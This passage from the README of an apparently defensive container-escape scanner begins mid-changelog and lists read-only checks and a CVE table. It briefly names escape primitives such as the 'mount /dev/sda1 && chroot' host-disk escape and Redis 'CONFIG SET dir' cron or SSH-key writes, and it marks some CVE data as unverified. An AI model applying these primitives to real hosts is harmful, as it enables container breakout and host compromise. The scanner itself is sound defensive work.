- **Per-distribution status, including partial fixes.** `distro_status` records fixed / not-affected / vulnerable per release, so an entry can express (for example) "Debian Trixie fixed, Bookworm and Bullseye still vulnerable" — a state the old single-fixed-version format could not represent.
- **SELinux enforcement check + system-state registry (check 11).** SELinux enforcing/permissive/disabled is now detected (previously only named), and generic system-state signals (MAC enforcement, user-namespace restriction, `/proc/sys` writability, CAP_SYS_ADMIN, root-mapping) are published to an internal registry that composite CVE checks consume instead of re-deriving. A `--dump-state` flag prints the registry.
- **New check 52 — container runtime version probe.** Best-effort, read-only detection of reachable runc / containerd / cri-o versions, giving the runc CVE entries a real three-state detection signal.
- **Expanded behavioural checks.** Check 2 now decodes 16 dangerous capabilities (adding CAP_BPF, CAP_PERFMON, CAP_DAC_OVERRIDE, CAP_MKNOD, CAP_SYS_CHROOT, CAP_NET_RAW, CAP_SYSLOG); check 11 reports `no_new_privs`; check 30 adds `impersonate` and `pods/attach` RBAC probes; check 47 adds `rds_tcp`, `vsock`, and `vmw_vsock_virtio_transport` to the dangerous-modules audit.

### v4.4 and earlier (2026-06)

Coverage expanded following the CVE monitor's gap analysis:

- **Four new read-only probes (checks 48-51):** io_uring reachability, kTLS/sockmap ULP attach surface, Kata Containers agent-socket exposure, and arm64 KVM/vGIC-ITS guest-to-host exposure.
- **Eight new CVE database entries**, including the first public KVM/arm64 guest-to-host escape (CVE-2026-46316 "ITScape", CVSS 9.3), the io_uring zcrx out-of-bounds write (CVE-2026-43121), and the ksmbd remote kernel use-after-free (CVE-2022-47939).
- **Two further kernel-LPE entries (2026-06-29):** CVE-2026-43503 ("DirtyClone", CVSS 8.8) — the fourth DirtyFrag-family page-cache-write variant, paired with Fragnesia/CVE-2026-46300 as one split remediation — and CVE-2026-46331 ("pedit COW", CVSS 8.5) — a partial-COW page-cache corruption in the `net/sched` `act_pedit` traffic-control action with a public `packet_edit_meme` PoC.
- **Two historical runc container-escape entries:** CVE-2019-5736 (the classic `/proc/self/exe` host-binary overwrite, CVSS 8.6, CISA KEV, fixed in runc 1.0-rc7) and CVE-2024-21626 ("Leaky Vessels", `process.cwd` leaked-fd breakout, CVSS 8.6, fixed in runc 1.1.12). Both are `check_type=manual` entries — the host runc version is generally not observable from inside a container, so a clean result is treated as *unknown* rather than *safe*, with check 52's runtime-version probe as the practical detection hook. The Leaky Vessels BuildKit siblings (CVE-2024-23651/23652/23653) are intentionally excluded as out-of-scope image-build tooling.
- **`check_type=manual`** in the CVE engine, letting the database track container-runtime and userspace CVEs (Kata, containerd, Podman, runc, cgroup release_agent) that do not reduce to a kernel version or module test.
- **SLSA Build L3 provenance** published with each release (signed `multiple.intoto.jsonl`), verifiable with `slsa-verifier`.

Kernel-CVE version data is now verified against NVD and the Debian/Ubuntu security trackers. A few distro-specific package strings remain marked `VERIFY` / `approx` in `cve_checks.conf` (notably the Podman `component_fixed`, and some exact Ubuntu `ABI.upload` builds) and should be confirmed against your distribution's security tracker before being relied upon for patch decisions. ITScape is arm64-only.


## Checks

### Container configuration

| # | Check | Severity |
|---|---|---|
| 1 | Privileged container (`--privileged`) | CRITICAL |
| 2 | Dangerous Linux capabilities (CAP_SYS_ADMIN, CAP_SYS_PTRACE, CAP_SYS_MODULE, etc.) | HIGH |
| 3 | Host namespace sharing (PID, network, IPC, UTS, mount) | HIGH |
| 11 | Seccomp / AppArmor / SELinux disabled or unconfined | MEDIUM |
| 27 | User namespace UID mapping (root-in-container = root-on-host) | HIGH |

### Filesystem and mounts

| # | Check | Severity |
|---|---|---|
| 4 | Dangerous host filesystem mounts (`/`, `/etc`, `/dev`, `/sys`, runtime sockets) | CRITICAL |
| 5 | `/proc` exposure (core_pattern, sysrq-trigger, kcore, kmem, PID1 environ) | CRITICAL |
| 8 | Writable cron directories | HIGH |
| 9 | Writable authentication files (`/etc/passwd`, `/etc/shadow`, `/etc/sudoers`) | CRITICAL |
| 13 | SUID/SGID binaries | MEDIUM |
| 17 | Writable dynamic linker config (`/etc/ld.so.preload`, `ld.so.conf.d`) | HIGH |
| 23 | OverlayFS upper directory writability / layer inspection | MEDIUM |
| 33 | OCI hook injection paths (`/run/oci/hooks.d`) | CRITICAL/MEDIUM |

### Kernel

| # | Check | Severity |
|---|---|---|
| 10 | `/dev/mem` access and ptrace scope | CRITICAL |
| 12 | cgroup v1 `release_agent` escape path | CRITICAL |
| 14 | Kernel version (informational; CVE checks handled by the engine) | INFO |
| 19 | cgroup v2 writability | MEDIUM |
| 22 | Kernel module loading status (`modules_disabled`) | INFO |
| 28 | eBPF exposure (CAP_BPF + bpf syscall availability) | CRITICAL |
| 29 | debugfs / tracefs mounted and accessible | HIGH |
| 32 | Kernel keyring exposure | HIGH |
| 34 | Page cache write primitives (splice + pipe2 syscall availability) | HIGH |
| 35 | Procfs namespace file descriptor leakage | MEDIUM |

### Kubernetes and cloud

| # | Check | Severity |
|---|---|---|
| 6 | Kubernetes service account token and RBAC permissions | HIGH-CRITICAL |
| 7 | Environment variable secret leakage | MEDIUM |
| 15 | Cloud instance metadata service reachable (AWS, Azure, GCP) | CRITICAL |
| 16 | Kubelet API exposed unauthenticated (ports 10250, 10255) | CRITICAL |
| 20 | Secret mount directories (`/run/secrets`, `/var/run/secrets`) | HIGH |
| 30 | Kubernetes RBAC active escalation path probing | HIGH-CRITICAL |

### Host access

| # | Check | Severity |
|---|---|---|
| 18 | Namespace escape tooling present (`nsenter`, `unshare`, `runc`, `crictl`) | MEDIUM |
| 21 | SSH private keys readable | HIGH |
| 31 | Additional container runtime sockets (Podman, BuildKit, Kata) | CRITICAL |

### Runtime and namespace (new checks 24-35)

This group covers the escape and runtime vectors added after the original 1-23 baseline. Checks 24 and 46 are handled by the config-driven CVE engine (see [CVE engine](#cve-engine)) rather than as standalone functions; the remainder are listed in their topical tables above and collected here for reference.

| # | Check | Severity |
|---|---|---|
| 24 | Copy Fail (CVE-2026-31431) AF_ALG page-cache write — via CVE engine | CRITICAL |
| 25 | NVIDIAScape (CVE-2025-23266) — NVIDIA Container Toolkit OCI hook LD_PRELOAD injection | CRITICAL |
| 26 | runc masked path race (CVE-2025-31133 / CVE-2025-52565 / CVE-2025-52881) | CRITICAL |
| 27 | User namespace UID mapping (root-in-container = root-on-host without remapping) | HIGH |
| 28 | eBPF exposure (CAP_BPF + bpf syscall availability) | CRITICAL |
| 29 | debugfs / tracefs mounted and accessible | HIGH |
| 30 | Kubernetes RBAC active escalation path probing | HIGH-CRITICAL |
| 31 | Additional container runtime sockets (Podman, BuildKit, Kata) | CRITICAL |
| 32 | Kernel keyring exposure | HIGH |
| 33 | OCI hook injection paths (`/run/oci/hooks.d`) | CRITICAL/MEDIUM |
| 34 | Core pattern and page cache write primitives (splice + pipe2 syscall availability) | HIGH |
| 35 | Procfs namespace file descriptor leakage | MEDIUM |

### Kernel hardening posture (new checks 36-47)

These checks read sysctl values from `/proc/sys` and compare them against the recommended hardening baseline. All are read-only. Values reflect the host kernel configuration.

| # | Parameter | Recommended | Risk |
|---|-----------|-------------|------|
| 36 | `kernel.kptr_restrict` | 2 | KASLR bypass |
| 37 | `kernel.dmesg_restrict` | 1 | Kernel address/register leakage |
| 38 | `kernel.randomize_va_space` | 2 | ASLR partial or disabled |
| 39 | `fs.protected_symlinks` / `fs.protected_hardlinks` | 1 | /tmp symlink and hardlink attacks |
| 40 | `fs.protected_fifos` / `fs.protected_regular` | 2 | FIFO stalling and O_CREAT confusion |
| 41 | `net.ipv4.tcp_syncookies` | 1 | SYN flood DoS |
| 42 | ICMP redirects / source routing / rp_filter | 0 / 0 / 1 | MitM on pod network |
| 43 | `net.ipv4.ip_forward` / IPv6 forwarding | informational | Expected on K8s nodes |
| 44 | `kernel.unprivileged_userns_clone` | 0 | User namespace prerequisite for most container escape CVEs |
| 45 | `kernel.perf_event_paranoid` | ≥ 2 | Spectre-class side-channel attacks |
| 46 | esp4 / esp6 / rxrpc modules | not loaded / blacklisted | Dirty Frag (CVE-2026-43284/43500), Fragnesia (CVE-2026-46300), DirtyClone (CVE-2026-43503) |
| 47 | Dangerous loaded modules audit | — | 15 modules checked incl. algif_aead, ksmbd, rds, rds_tcp, nf_tables, dccp, sctp, bluetooth |

### Runtime escape-surface probes (new checks 48-56)

Read-only reachability probes for container-escape and LPE attack surfaces flagged by the CVE monitor's gap analysis. Each tests whether a subsystem is reachable from the current context (syscall, socket, or socket-file presence) without attempting to trigger any vulnerability. They complement the version/module/socket detection done by the CVE engine.

| # | Check | Severity | Related CVE(s) |
|---|---|---|---|
| 48 | io_uring reachability (`io_uring_setup(2)` + `io_uring_disabled` state) | HIGH | CVE-2026-43121 (zcrx OOB) and the io_uring LPE class |
| 49 | kTLS / sockmap ULP attachable (`setsockopt(TCP_ULP, "tls")`) | MEDIUM | kTLS/sockmap "Reverse Order" UAF, `tls_sk_proto_close()` UAF (no CVE yet) |
| 50 | Kata Containers agent socket / shared dir exposure | HIGH/MEDIUM | CVE-2026-41326 (CopyFile symlink subversion) |
| 51 | KVM/arm64 vGIC-ITS guest-to-host exposure (arch-aware) | HIGH/INFO | CVE-2026-46316 (ITScape) |
| 52 | Container runtime version probe (runc / containerd / cri-o, best-effort read-only) | CRITICAL/MEDIUM/INFO | CVE-2019-5736, CVE-2024-21626 (runc escapes) |
| 53 | Docker Engine daemon version + AuthZ plugin configuration probe (socket API, `dockerd` binary fallback) | CRITICAL/MEDIUM/INFO | CVE-2026-34040 (Docker Engine AuthZ bypass) |
| 54 | DRM render-node reachability (`/dev/dri/renderD*` / `card*`, read-only; ≥6.18 kernel gate) | HIGH/MEDIUM/INFO | CVE-2026-46215 (GEM `change_handle` UAF) |
| 55 | XFS reflink reachability (`/proc/mounts` + read-only `xfs_info`; reflink=1 detection) | HIGH/MEDIUM/INFO | CVE-2026-64600 (RefluXFS) |
| 56 | net/sched tc-action reachability (CAP_NET_ADMIN direct or via unprivileged userns; `act_gact`/`cls_flower` availability) | HIGH/MEDIUM/INFO | CVE-2026-53264 (act_api UAF) |

> Check 51 is architecture-aware: on x86_64 it reports "not applicable"; on arm64 it distinguishes a KVM host (`/dev/kvm` present) from a guest vantage point (GICv3/ITS present, no `/dev/kvm`) and adjusts severity accordingly.

> Check 52 reads any reachable runc / containerd / cri-o binary and runs `<binary> --version` (never executing untrusted output, never writing). Because a container usually cannot see the host runtime binary, it uses a three-state verdict: a reachable version is compared directly; if none is reachable but the process is unmapped in-container root, it reports the runc-escape preconditions as *potentially exposed*; otherwise the version is *unknown* — never silently *safe*. Its runc verdict is also cached and consulted directly by the CVE-database `manual` entries for CVE-2019-5736 and CVE-2024-21626 (see [Config-driven CVE checks](#config-driven-cve-checks)), so a reachable binary produces a definitive per-CVE finding rather than a static advisory.

> Check 53 targets the Docker **daemon** rather than a runtime binary. It prefers querying the daemon socket directly (`/version` + `/info` over `--unix-socket`) because that's the only vantage point from which the AuthZ plugin configuration — the precondition for CVE-2026-34040 to matter — is observable at all; a vanilla Docker install with no AuthZ plugin is not affected by this specific CVE even if the version is old. When the socket isn't reachable, it falls back to a `dockerd` binary at a host-mounted path (mirroring check 52's technique) but is explicit that AuthZ-plugin status can't be confirmed that way, and marks the finding verify-required rather than assuming safety either way. Unlike check 52's runc verdict, check 53's result is not yet cross-referenced by a `cve_checks.conf` entry — see [v4.7.3 changelog](#v473--docker-engine-daemon-level-check-cve-2026-34040).

### MAC confinement depth (new checks 57-59)

These extend the binary "is it on?" answer of check 11 with the mode-, domain-, and stack-level detail that determines whether AppArmor/SELinux is actually confining the container. All three are strictly read-only. They publish their findings to the system-state registry (`APPARMOR_MODE`, `SELINUX_DOMAIN`, `SELINUX_MCS`, `LSM_STACK`, `LSM_MAC_ACTIVE`) so cross-references stay inspectable via `--dump-state`.

| # | Check | Severity |
|---|---|---|
| 57 | AppArmor confinement depth — enforce vs **complain** vs unconfined; unconfined + CAP_SYS_ADMIN pairing; runtime-default vs bespoke profile; missing kernel mediation (mount/ptrace/signal/network) | HIGH/MEDIUM/INFO |
| 58 | SELinux domain & MCS — `unconfined_t`/`spc_t` vs `container_t`; missing MCS categories (no inter-container isolation); escape-relevant booleans (`container_manage_cgroup`, `virt_use_execmem`, …) | HIGH/MEDIUM/INFO |
| 59 | Active LSM stack composition — reads `/sys/kernel/security/lsm`; flags MAC userspace present but **no MAC LSM in the active stack** (installed-but-inactive); notes lockdown/bpf/yama | HIGH/INFO |

> **Complain mode (check 57)** is the highest-value addition: an AppArmor profile in complain mode logs policy violations but *allows* them, so to an operator checking only whether a profile is "applied" it looks protected while providing no access control at all. Check 11 treated any non-`unconfined` label as OK and so reported complain-mode profiles as fine.

> **Domain vs mode (check 58):** two systems both reporting `Enforcing` can be worlds apart — `container_t` with a unique category pair is properly confined, whereas `spc_t` (the signature of `--privileged` / `label=disable`) or `unconfined_t` is effectively unconfined. Check 58 reads the *domain*, not just the mode.

> **CVE-2025-52881 cross-reference:** when check 26 finds a vulnerable runc, checks 57 and 58 downgrade an otherwise-enforcing profile/domain to "present but bypassable" (via the `RUNC_LSM_BYPASS` state flag), so an enforce-mode result is never over-trusted while the runtime CVE is unpatched.

### KVM/x86 shadow-MMU exposure (new check 60)

The x86 counterpart to check 51's arm64 ITScape probe. The two x86 KVM shadow-MMU escapes in the CVE database — Zapscape (CVE-2026-64561) and Januscape (CVE-2026-53359) — were version-only entries with no behavioural signal; check 60 adds the reachability precondition. Read-only: `uname`, `stat`/`-w` on `/dev/kvm`, `/proc/modules`, and `/sys/module/kvm_*/parameters/nested` — it never opens `/dev/kvm`, issues no KVM ioctls, and creates no VM.

| # | Check | Severity | Related CVE(s) |
|---|---|---|---|
| 60 | KVM/x86 shadow-MMU exposure — `/dev/kvm` writability / world-writability + nested-virt state (x86-arch-gated) | HIGH/MEDIUM/INFO | CVE-2026-64561 (Zapscape), CVE-2026-53359 (Januscape) |

> **Why writability, not just presence.** These bugs are reached by creating a VM through `/dev/kvm`. On RHEL / AlmaLinux / Rocky / CloudLinux families `/dev/kvm` is world-writable (0666), so any local user — or a process in a container that has `/dev/kvm` exposed — can reach the shadow-MMU code and drive the use-after-free *without already being inside a nested guest*. That makes these a direct unprivileged-to-root LPE on those distros and a container-to-host escape wherever `/dev/kvm` is reachable, not the nested-virt-only issue the CVE entries originally described. Check 60 grades: writable-here → HIGH (escape/LPE precondition, flagged harder inside a container); world-writable 0666 → HIGH (any-local-user LPE precondition); present + nested virt enabled → MEDIUM (classic guest→host path); locked-down + nested-off → OK. It confirms reachability only — the authoritative patched/unpatched verdict comes from the CVE engine's kernel-version result for both CVEs.

### Unauthenticated network services (check 61, `--network`)

The only check that reaches beyond the local system, and the only one that is **off by default** — it runs solely when `--network` is passed. It detects unauthenticated data services reachable from the Pod's own network position and is **connect-and-identify only**: TCP connect, one read-only protocol command, read the banner, close. No writes, no `CONFIG SET`, no auth brute-forcing, no keyspace access, no exploitation — the finding is "reachable and unauthenticated," and weaponisation is left to the operator within scope. It does not duplicate cloud metadata (check 15), kubelet, or the SA-token RBAC probe, which already run in the default battery; it covers only the unauthenticated *data-service* gap.

| Service | Port(s) | Read-only probe | If unauthenticated |
|---|---|---|---|
| Redis | 6379 / 6380 | `INFO server` | **HIGH** — RCE-on-host primitive (`CONFIG SET dir` → cron/SSH-key/module write) |
| etcd | 2379 | `GET /version`, `/health` | **CRITICAL** — reads all Kubernetes secrets and control-plane state |
| Docker Engine API | 2375 / 2376 | `GET /version` | **CRITICAL** — root-equivalent on the Docker host (mount host `/`, run privileged) |
| Elasticsearch | 9200 | `GET /` | **HIGH** — bulk data disclosure/tampering (often logs, PII, secrets) |
| Memcached | 11211 | `version` | **MEDIUM** — data disclosure/poisoning; UDP amplification source |
| MongoDB | 27017 | TCP connect only | **LOW** — reachability only (wire protocol not spoken; auth not verified) — escalate on manual check |

> **Scope discipline.** Targets are limited to `127.0.0.1`, the node/default-gateway IP, and the `*_SERVICE_HOST` / `*_SERVICE_PORT` endpoints Kubernetes injects into the Pod's own environment — services the Pod is already wired to or adjacent to. It **does not sweep arbitrary networks**; a broader in-cluster sweep would be scanning the client's network and needs separate authorisation. Every probe is bounded by a short `timeout` so it cannot hang, and the check prints an explicit *"ACTIVE PROBING ENABLED — confirm targets are in scope"* notice before probing. Because it makes outbound connections, only run `--network` when the targets are within your engagement scope.

### Kernel live-patching status (new check 62)

A blind spot in any version-based scanner: **kernel live-patching agents patch CVEs without changing `uname -r`**. A host running KernelCare, Canonical Livepatch, kpatch or Ksplice can be fully patched against a CVE while still reporting a vulnerable-looking kernel version — and, less often, the reverse. Check 62 detects the agent and makes the rest of the report honest about it.

| # | Check | Severity | Detects |
|---|---|---|---|
| 62 | Kernel live-patching status — live-patch agent present and effective patch level | INFO (no agent) / WARN (agent present) | KernelCare/`kcarectl`, Canonical Livepatch (`canonical-livepatch`), `kpatch`, Ksplice/`uptrack`, native `/sys/kernel/livepatch` |

> **What it changes.** With no agent, it emits an INFO (`No kernel live-patching agent detected`) and nothing else changes. When an agent **is** present, it records the effective patch level where the tool exposes one (e.g. `kcarectl --uname`) and appends a note to every version-based CVE verdict below: *"live-patching active — a live patch may already fix this without a version change; confirm via the live-patch tool, not `uname`."* Strictly read-only — it only queries agent status (`kcarectl --uname`, `canonical-livepatch status`, `kpatch list`, `uptrack-show`, reads of `/sys/kernel/livepatch`); it applies, enables and changes nothing.

### OpenSSH *sshole password-auth bypass (new check 63)

A dedicated check for **\*sshole (CVE-2026-123158)**, the OpenSSH password-authentication bypass on musl-based systems — Alpine above all, so it is squarely a Kubernetes concern. On musl, sshd's own password check (used when sshd is built/run **without PAM**) accepts an oversized password (257–1024 bytes) for accounts whose `/etc/shadow` field is `*` (no password), letting a remote attacker authenticate as that account with no valid credentials. Fixed in OpenSSH 10.6p2 and Alpine package backports; exploited in the wild within hours of disclosure. Ported read-only from the author's [MaSSHole](https://github.com/liamromanis101/MaSSHole) checker.

| # | Check | Severity | Detects |
|---|---|---|---|
| 63 | OpenSSH *sshole password-auth bypass (CVE-2026-123158) | CRITICAL (IOC) / HIGH (exposed) / MEDIUM (unpatched or needs-restart) / INFO (not affected) | musl-linked sshd, built/run without PAM, `PasswordAuthentication yes`, OpenSSH < fixed version, and an account with a `*` shadow field reachable via password auth |

> **How it decides.** The check runs a layered, read-only audit mirroring MaSSHole `--local`: (1) is OpenSSH sshd present (Dropbear / none ⇒ not affected); (2) is it linked against **musl** (glibc ⇒ not affected, early exit); (3) **patch level** — Alpine package vs the per-branch fixed version via `apk version -t`, else the upstream banner vs 10.6p2, handling the ambiguous bare-`10.6` banner (10.6p1 vulnerable vs 10.6p2 fixed look identical) and a running sshd on a deleted/replaced binary; (4) **config** via `sshd -T` (with a config-grep fallback) — `UsePAM` (PAM ⇒ not affected), `PasswordAuthentication`, `PermitRootLogin`; (5) **accounts** — SHA-256/512 hashes present (a reported precondition) and any account with a `*` shadow field that is reachable via password auth, evaluated per-user with `sshd -T -C` so `Match` blocks are honoured; (6) **indicators of compromise** — `Accepted password` log lines for password-less accounts. It **never sends a password and never attempts the bypass**, needs root for the `/etc/shadow` and `sshd -T` steps, and publishes `SSHOLE_STATUS` and related facts to the system-state registry (`--dump-state`).

### Escape-primitive and hardening checks (new checks 64–69)

Six read-only checks (v4.8.6) closing classic escape-primitive and container-hardening gaps.

| # | Check | Severity | Detects |
|---|---|---|---|
| 64 | Kernel usermode-helper write primitives | CRITICAL / HIGH | Writable `/proc/sys/kernel/modprobe` (modprobe_path), `/sys/kernel/uevent_helper`, or `/proc/sys/fs/binfmt_misc/register` — the escape siblings of `core_pattern`, each runs an attacker path as root on the host when its trigger fires |
| 65 | Host block-device node exposure | CRITICAL | Block special files in `/dev` (`sd*`, `nvme*`, `vd*`, `xvd*`, `dm-*`, `mapper/*`, `md*`, `mmcblk*`) — the `mount /dev/sda1 && chroot` host-disk escape |
| 66 | Shared process namespace / inter-container visibility | MEDIUM | Sibling-container processes visible in this PID namespace (Kubernetes `shareProcessNamespace` / `--pid=container:`) — lateral path to a neighbour's `/proc/<pid>/{mem,environ}`; defers host-PID to check 3 |
| 67 | Host D-Bus / systemd private socket exposure | HIGH | `/run/dbus/system_bus_socket`, `/run/systemd/private` and similar mounted into the container — a direct escape via host service-management APIs |
| 68 | Writable container root filesystem | MEDIUM | Root mounted read-write (`readOnlyRootFilesystem` not in effect), read from `/proc/self/mountinfo` — no write probe |
| 69 | `/proc/sysrq-trigger` writability | MEDIUM | Writable magic-SysRq trigger — a single container can crash/reboot/kill-all the host node (host-wide DoS) |

> All six are strictly read-only (`-w`/`-b`/`-S` tests and mount-option reads — no write probes) and publish their results to the system-state registry (`--dump-state`).

### gVisor, Calico, Kubernetes control plane, glibc, Use-After-Rebirth (new checks 72–78)

| # | Check | Severity | Detects | Mitigating factors tested |
|---|---|---|---|---|
| 72 | gVisor sandbox detection (CVE-2026-96812 / Xint chain) | MEDIUM (gVisor: confirm runsc) / INFO | gVisor via dmesg banner and synthetic `/proc/version`; publishes `SANDBOX_RUNTIME` | runsc version must be confirmed on the node; host-kernel CVE verdicts suppressed inside the sandbox |
| 73 | Calico FlexVolume escape (CVE-2026-129109) | CRITICAL / HIGH / MEDIUM / LOW (mitigated) / INFO | Calico presence, `calico-node` version + edition vs fixes | FlexVolume driver absent/disabled; identity cannot create pods/workloads; namespace PSA `restricted`; no cluster-wide pod-create |
| 74 | Kubernetes control plane (CVE-2026-124275 / CVE-2026-126533) | HIGH / MEDIUM / LOW / INFO | API server version vs 1.37.4 / 1.36.8 / 1.35.12; managed builds defer | Identity lacks CRD write / namespaced create; upstream ValidatingAdmissionPolicies present **and bound** |
| 75 | glibc OUTPUT_CHARSET setuid LPE (CVE-2026-136270) | HIGH / MEDIUM / LOW (mitigated) / INFO | glibc version + distro package vs fixed builds; musl ⇒ N/A | Already root; `no_new_privs`; no setuid-root binaries; nosuid rootfs; no `.mo` catalogs; userns remap |
| 78 | Sysbox SyncJack (CVE-2026-138002) | HIGH (traversing data-root) / MEDIUM (root + special volume) / LOW / INFO | Sysbox via sysbox-fs FUSE on `/proc/sys`, `sysboxfs` source, `/var/lib/sysbox` roots | Container root; special volumes mounted; inner `daemon.json` `data-root` traversal; release and workaround flags confirm-on-node |
| 52+ | runc / crun tmpcopyup (CVE-2026-151720 / CVE-2026-133553) | HIGH / MEDIUM / LOW (Docker/containerd) / INFO | runc and crun versions vs 1.4.5 / 1.5.4 / 1.6.1 and 1.32 | Container manager (Docker/containerd never use tmpcopyup); writable volume mounts; userns remap |
| 77 | Dirty Wrap kTLS reachability (CVE-2026-145930) | HIGH (tls loaded/built in) / MEDIUM (loadable) / INFO (mitigated) | `tls` module state (loaded / built-in / not loaded / no module support); side-effect-free `TCP_ULP` probe | seccomp/LSM deny of `TCP_ULP`; not loaded and no CAP_NET_ADMIN or unprivileged userns to load it; publishes `MITIGATION_CVE-2026-145930` |
| 76 | Use-After-Rebirth posture (CVE-2026-143204 / CVE-2026-143466) | OK (IPv6 blocked) / LOW (reachable) | Whether `AF_INET6` sockets can be created; `IPV6_ADDRFORM` presence as supporting evidence | Publishes `MITIGATION_CVE-2026-143466` so the engine reports the version verdict as *mitigated* |

> Each of these checks owns its CVE's finding (`CVE_OWNER_<CVE>`), so the config-driven engine does not add a duplicate static advisory. Kubernetes probes are GETs and SelfSubjectAccessReviews only; nothing is created, including no `--dry-run` objects. To prove admission blocks the Calico FlexVolume path, run `kubectl apply --dry-run=server` with a flexVolume pod yourself.

### Userspace-crypto (AF_ALG) reachability — mitigation posture (new check 71)

A **mitigation** check, not a vulnerability check — part of the tool's defensive remit of verifying the controls that neutralize known bugs. AF_ALG (socket family 38) is the heap-grooming oracle the public **CVE-2026-99567** (assoc_array keyring LPE) exploit relies on, and the direct attack surface for the AF_ALG CVE family (**Copy Fail** CVE-2026-31431, the AF_ALG concurrent-write race **CVE-2025-39964**). The researcher's named interim mitigation for CVE-2026-99567 is to block unprivileged AF_ALG access; this check reports whether that control is in place.

| # | Check | Severity | Detects |
|---|---|---|---|
| 71 | Userspace crypto (AF_ALG) reachability (keyring-LPE heap-oracle mitigation) | OK (blocked) / LOW (reachable) / INFO (indeterminate) | Whether an unprivileged process can open an `AF_ALG` socket, i.e. whether the seccomp-deny / `algif_*` blacklist mitigation is in effect |

> **Strictly read-only, zero offensive testing.** The probe opens an `AF_ALG` socket and immediately closes it — a capability check only, with no `bind()` to any algorithm, no transform load, no crypto operation, and no exploitation. **Blocked** ⇒ `OK` (the CVE-2026-99567 heap-oracle / AF_ALG-family mitigation is in place). **Reachable** ⇒ a `LOW` hardening finding noting that the Docker/Kubernetes default seccomp profile does *not* block AF_ALG, with the remediation (seccomp deny `socket(AF_ALG)` and/or blacklist `algif_skcipher` / `algif_hash` / `algif_aead`). Publishes `AFALG_REACHABLE`. Falls back to `algif_*` module inference when `python3` is unavailable.

### NVIDIA GPU driver checking (new check 70)

A dedicated check for the two NVIDIA Linux GPU **driver** container-escape bugs disclosed 2026-11-12 — **NvRoot (CVE-2026-47591)** and **ForgePtr (CVE-2026-47501)**. Both let an unprivileged process in a GPU-enabled container reach **host root with only access to the NVIDIA device nodes** (no privileged container, no `CAP_SYS_ADMIN`), so they matter on GPU/ML nodes and rented-GPU multi-tenant hosts. These are **driver-version** bugs that cannot live in the kernel-version CVE engine, so check 70 reads the driver version directly.

| # | Check | Severity | Detects |
|---|---|---|---|
| 70 | NVIDIA GPU driver exposure & version (NvRoot / ForgePtr) | HIGH / MEDIUM | NVIDIA device nodes in the container (`/dev/nvidia0…`, `/dev/nvidiactl`, `/dev/nvidia-uvm`, `/dev/nvidia-caps`, `/dev/nvidia-modeset`) + driver version (`/sys/module/nvidia/version`, `/proc/driver/nvidia/version`, `nvidia-smi`) checked against the NvRoot per-branch fixes (610.57.04 / 595.91.07 / 580.178.04) and the ForgePtr fix (615.71.09) |

> **How it decides.** No NVIDIA nodes ⇒ not a GPU container, not reachable (OK). GPU exposed but version unreadable ⇒ MEDIUM (confirm against NVIDIA's 2026-09-30 bulletin). Version readable ⇒ HIGH per-CVE finding when below the fix point, with the exact per-branch thresholds encoded (and a "confirm against the bulletin" MEDIUM for branches whose backport point isn't known). It is **read-only** — it opens no GPU device and triggers nothing — and is **distinct from NVIDIAScape / Container Toolkit** (CVE-2025-23266, check 25) and generic DRM render nodes (check 54); updating runc or the toolkit does not fix these. Structured so the ~25 further NVIDIA driver CVEs still to be published slot straight in. Publishes `NVIDIA_GPU_EXPOSED`, `NVIDIA_DRIVER_VERSION`, `NVIDIA_NVROOT_STATUS`, `NVIDIA_FORGEPTR_STATUS`.

### Config-driven CVE checks

CVE checks are loaded from `cve_checks.conf` and run by the embedded engine. The database ships with eighty-two entries and can be updated independently of the script. See [CVE engine](#cve-engine) below.

Kernel-CVE entries carry authoritative NVD version data in an enriched schema: `upstream_ranges` (NVD CPE affected/fixed ranges for vanilla kernels), `distro_status` (per-distribution-release fixed / not-affected / vulnerable, with exact package versions for Debian and Ubuntu), and `vendor_defer` (distributions such as RHEL / Amazon / SUSE whose back-ports can't be judged from a version string). The engine reads these to produce a **vulnerable / not-affected / defer / unknown** verdict appropriate to the running system, rather than a naive comparison.

| CVE | Name | CVSS | ITW | CISA KEV |
|-----|------|------|-----|----------|
| CVE-2026-43494 | PinTheft (RDS + io_uring page-cache overwrite) | 7.8 | | |
| CVE-2026-31431 | Copy Fail | 7.8 | ✓ | ✓ |
| CVE-2026-46333 | Ptrace Credential Hijack | 7.8 | ✓ | |
| CVE-2026-23111 | nf_tables Catchall Verdict-Map UAF | 7.8 | | |
| CVE-2026-46300 | Fragnesia ESP | 7.8 | | |
| CVE-2026-43503 | DirtyClone | 8.8 | | |
| CVE-2026-46243 | CIFSwitch (CIFS SPNEGO upcall LPE) | 7.8 | | |
| CVE-2026-43284 | Dirty Frag ESP | 8.8 | ✓ | |
| CVE-2026-43500 | Dirty Frag RxRPC | 7.8 | ✓ | |
| CVE-2026-46331 | pedit COW (act_pedit partial-COW) | 8.5 | | |
| CVE-2024-1086 | Flipping Pages | 7.8 | ✓ | ✓ |
| CVE-2025-21756 | Attack of the Vsock | 7.8 | | |
| CVE-2025-38352 | Chronomaly | 7.0 | ✓ | |
| CVE-2025-38617 | Packet Socket Race | 7.8 | | |
| CVE-2023-0386 | OverlayFS SetUID Copy-Up (FUSE) Privilege Escalation | 7.8 | ✓ | ✓ |
| CVE-2022-0847 | DirtyPipe | 7.8 | | |
| CVE-2016-5195 | DirtyCOW | 7.8 | ✓ | ✓ |
| CVE-2026-46316 | ITScape (KVM/arm64 guest-to-host escape) | 9.3 | | |
| CVE-2026-43121 | io_uring zcrx Freelist OOB | 7.0 | | |
| CVE-2022-47939 | ksmbd Tree-Disconnect UAF | 9.8 | | |
| CVE-2026-41326 | Kata CopyFile Symlink Subversion | 8.2 | | |
| CVE-2026-46680 | containerd runAsNonRoot Bypass | 7.3 | | |
| CVE-2026-55686 | Podman WORKDIR Symlink Host Write | 5.3 | | |
| CVE-2026-41579 | runc /dev Symlink Limited Host Write | 3.3 | | |
| CVE-2019-5736 | runc /proc/self/exe Host Binary Overwrite | 8.6 | ✓ | ✓ |
| CVE-2024-21626 | runc process.cwd Leaked-FD Container Breakout (Leaky Vessels) | 8.6 | | |
| CVE-2022-0492 | cgroup release_agent Escape | 7.0 | ✓ | ✓ |
| CVE-2026-53359 | Januscape (KVM/x86 shadow-MMU guest-to-host UAF) | 8.8 | | |
| CVE-2026-46113 | KVM Shadow-MMU UAF (Januscape companion) | VERIFY | | |
| CVE-2026-53362 | IPv6 Fragmentation Container Escape | VERIFY | | |
| CVE-2026-46242 | Bad Epoll (epoll `ep_remove()` race UAF) | VERIFY | | |
| CVE-2026-43499 | GhostLock (futex priority-inheritance UAF) | VERIFY | | |
